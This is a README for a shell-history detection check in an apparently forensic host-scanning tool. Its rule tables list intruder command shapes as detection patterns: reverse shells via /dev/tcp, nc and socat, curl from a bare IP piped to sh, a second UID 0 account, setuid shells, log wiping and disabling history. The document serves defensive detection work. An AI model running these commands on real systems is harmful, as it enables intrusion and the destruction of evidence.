# shell-history

Looks at the files in which shells keep the commands people typed, for two
kinds of trace:

1. **A history that was made to disappear.** Linking `.bash_history` to
   `/dev/null` is one of the first things intruders and their install
   scripts do after getting a shell.
2. **What the history still holds.** A reverse shell, a wiped login
   record, a second root account or a miner, typed by whoever had that
   account's shell. And any history at all for an account that cannot log
   in (`www-data`, `nobody`): a service does not type commands, so someone
   had a shell through it.

ATT&CK: [T1070.003](https://attack.mitre.org/techniques/T1070/003/)
(Indicator Removal: Clear Command History),
[T1059.004](https://attack.mitre.org/techniques/T1059/004/) (Command and
Scripting Interpreter: Unix Shell).

Tier: file (the history files of every home are watched). A history changes
at every logout, but a re-run reads a few small files, and a finding is
reported again only when the set of matching lines changes, not when the
history merely grows.

## What it reads

In every home directory (`/etc/passwd`, `/root`, `/home/*`), in `/` (where
a shell started as an account without a home writes its history), and in
`/nonexistent` and `/var/empty` when they exist:

`.bash_history`, `.zsh_history`, `.zhistory`, `.ash_history`,
`.sh_history`, `.history`, `.local/share/fish/fish_history`.

- The newest 2 MiB of each file are read (tens of thousands of commands);
  a note says when a file was longer.
- Formats: plain lines, bash's `#1700000000` time lines, zsh's extended
  format (`: 1700000000:0;command`) and its encoding of non-ASCII bytes,
  lines continued with a backslash, fish's `- cmd:` / `when:` records,
  CRLF line ends. When the file keeps times, the time of a matching
  command is shown.
- The owner of the file says whose history it is (a shell writes its
  history as the account it runs as). Two accounts with one home, or two
  links to one file, are read once.
- A history that is a link to a real file elsewhere (a dotfile manager, a
  central log directory) is read where it is.
- Everything is read through the scanned root, so the check works on a
  detached disk (`--root`). It needs root to read other accounts'
  histories; unreadable files are counted in a note.

`.mysql_history`, `.psql_history`, `.python_history`, `.rediscli_history`,
`.lesshst`, `.viminfo`, `.node_repl_history` and `.sqlite_history` are
never read. Hardening guides tell administrators to link them to
`/dev/null`, so that alone is no finding; they are named in the evidence
when the shell history of the same home is gone as well.

## What it reports

### A history that cannot hold anything

| Finding | Severity | Why |
| --- | --- | --- |
| The shell history of **root**, or of a **service account**, is a link to `/dev/null` or another device, a directory, a device node, a named pipe, or a link that loops (`gone:<path>`) | Suspicious | Administrators want this record and audit rules ask for it; intruders remove it first. For a service account it also means someone had a shell as that account. |
| The same for a **person's** account | Review | Some people do this for privacy. |
| A history with a run of 256 or more zero bytes, or nothing but zero bytes (`zeros:<path>`) | Review | A shell never writes those. A tool that wipes a file in place does; so does a disk that lost power during a write. |

Not reported: an empty or missing history (new accounts, `HISTFILE` set
elsewhere, accounts only used by scripts), a link to a file that does not
exist yet (the shell creates it), a history older than the last login.
Immutable and append-only flags are the business of
[file-attrs](../file-attrs/README.md); a `HISTFILE=/dev/null` line in a
start-up file is reported by [shell-init](../shell-init/README.md).

### Commands in a history (`typed:<path>`)

Each command is matched against rules of three strengths.

| Strength | Commands |
| --- | --- |
| **strong** | A reverse shell (`bash -i >& /dev/tcp/...`, `nc -e`, `mkfifo ... nc`, `socat ... exec:`, the python/perl/php/ruby one-liners). Starting a miner: a miner's name as the program, `stratum+tcp://`, `--donate-level`, a listed mining pool (`ioc` data and `/etc/spoor/ioc.d`). `base64 -d` piped into a shell or interpreter. A download run at once from a **bare internet address** or an **anonymous paste or upload site** (`curl http://203.0.113.9/x.sh \| sh`, pastebin, transfer.sh, `.onion`). A second UID 0 account (`useradd -o -u 0`, a `:0:0:` line appended to `/etc/passwd`). A set-user-ID shell (`chmod u+s /bin/bash`, `chmod 4755` on a copy of a shell). Deleting, emptying or editing the login records: `wtmp`, `utmp`, `lastlog`, `faillog`, `auth.log`, `secure`, the audit log, or all of `/var/log`. |
| **medium** | Switching the history off or deleting it (`unset HISTFILE`, `HISTFILE=/dev/null`, `HISTSIZE=0`, `set +o history`, `history -c`, `rm`/`shred`/`>` on a history file, `ln -s /dev/null ~/.bash_history`, `kill -9 $$`). `chattr +i`/`+a` on `authorized_keys`, cron files, `/etc/passwd`, `shadow`, `sudoers`, `ld.so.preload` or a temporary file. `setcap` with a capability that amounts to root. Writing `/etc/ld.so.preload`; `LD_PRELOAD` from a temporary or hidden directory. `insmod` of a module in a temporary or hidden place. `chmod` set-user-ID on a file in a temporary directory. Starting a program kept in `/dev/shm` or in a hidden place under `/tmp` or `/var/tmp`. A download run at once from a bare private address. A miner's name outside a search (downloaded, unpacked, configured). A login key written into **another** account's `authorized_keys` by someone who is not root. |
| **minor** | A download piped into a shell from a named host (`curl -fsSL https://get.docker.com \| sh`). Stopping or disabling a security tool, the firewall or the logger (`systemctl stop auditd`, `setenforce 0`, `ufw disable`, `iptables -F`, `auditctl -e 0`), switching off a kernel protection. Emptying or deleting `syslog`, `messages`, `kern.log`, `btmp`; `journalctl --vacuum-time=1s`. Root writing a login key for another account. |

| Finding | Severity |
| --- | --- |
| One strong command | Suspicious |
| Unusual commands **typed together** (within 40 commands of each other): two different medium rules, or one medium rule and three different minor ones | Suspicious |
| A medium command, alone | Review |
| Only minor commands, or none | nothing |
| **Any command** in the history of a service account that has no login shell (a system account below `UID_MIN`, `nobody`, a systemd dynamic user, whose shell is `nologin` or `false`) | Review; Suspicious with a medium or strong command |

There is no listing of ordinary histories: what people type is private,
and nothing of an ordinary history appears in a report.

A system account **with** a login shell (`postgres`, `git`, `oracle`) is
treated like a person: administrators do `su - postgres` and type there.

## What is shown, and what is not

A history is full of passwords typed on the command line, and evidence is
sent in notifications. So:

- only matching lines are shown (at most 5, strongest first, then newest),
  never their neighbours; for a service account's history with no matching
  line only the number of commands is shown;
- every line shown is cut to 160 characters, control characters are
  removed, and passwords and tokens are replaced by `***`: URL
  credentials, `--password`/`--token`, `-p<password>`, `NAME_PASSWORD=`,
  `TOKEN=`, `SECRET=`, `-u user:password`, `Authorization:` and API key
  headers, `sshpass -p`, `redis-cli -a`, `echo <password> | sudo -S` (also
  `chpasswd`, `passwd`, `docker login`), `htpasswd -b`, `useradd -p`, AWS
  access key IDs, GitHub, GitLab, Slack, npm and `sk-` tokens, JWTs.

Redaction is pattern matching: a password in a form not listed above, on a
line that matches a rule, would be shown. The fingerprint is a hash and
holds no text.

## False positives

- **Your own security tests.** A reverse shell you typed while testing a
  detection is the same line an intruder types. Accept it once
  (`spoor accept`); it is reported again only when a new matching line
  appears.
- **Cleanup after an earlier incident** that involved the same commands
  (`chattr -i` is not matched, but `chattr +i` on `authorized_keys` to
  protect it is).
- **A history deliberately linked to `/dev/null`** by its owner.
- **Kernel or appliance developers** who load modules from hidden build
  directories, or run programs from `/dev/shm`.
- **A shell opened as a service account on purpose**
  (`sudo -u www-data -s`).
- **Zero bytes after a crash**: XFS and ext4 can leave zero-filled blocks
  in a file that was being written when the power went.

Commands that administrators type every day were tried against the rules
and are not findings: installers piped into a shell, `echo > /dev/tcp/host/port`
port tests, `truncate -s 0 /var/log/syslog`, `history -a; history -c; history -r`,
`kubectl ... | base64 -d`, `ps aux | grep xmrig`, `systemctl stop firewalld`,
adding a key to one's own `authorized_keys`.

## Verify by hand

```sh
ls -la ~root/.bash_history /home/*/.bash_history      # links, directories, sizes
sudo sed -n '120,130p' /root/.bash_history             # the lines around a match
sudo grep -n -E '/dev/tcp|wtmp|HISTFILE|chmod (u\+s|4)' /root/.bash_history /home/*/.bash_history
getent passwd www-data; sudo ls -la ~www-data          # a service account with a history
last -F | head; sudo lastb | head                      # who logged in around that time
```

With bash time stamps (`HISTTIMEFORMAT` set), `HISTTIMEFORMAT='%F %T ' history`
shows when each command was typed.

## Limits

- **The history is the intruder's to edit.** Anyone with the account's
  shell can delete lines, start commands with a space
  (`HISTCONTROL=ignorespace`), `unset HISTFILE` before typing, or kill the
  shell so nothing is saved. A clean history proves nothing; a line in it
  is evidence.
- A history kept somewhere else (`HISTFILE=...`, `ZDOTDIR`, a custom
  shell) is not found. Only the file names above are read.
- Only the newest 2 MiB are read.
- "Typed together" is counted in commands, not minutes; several sessions
  writing one file interleave.
- The rules read each command as text. Variables, aliases and commands
  built at run time (`$(printf ...)`, `eval`) are not expanded.
- An empty history for an account that logged in many times is not
  reported: the check does not read the login records.
- Rules match the shapes intruders are known to type. A quiet intruder who
  types only ordinary commands as root or a person is not found here.
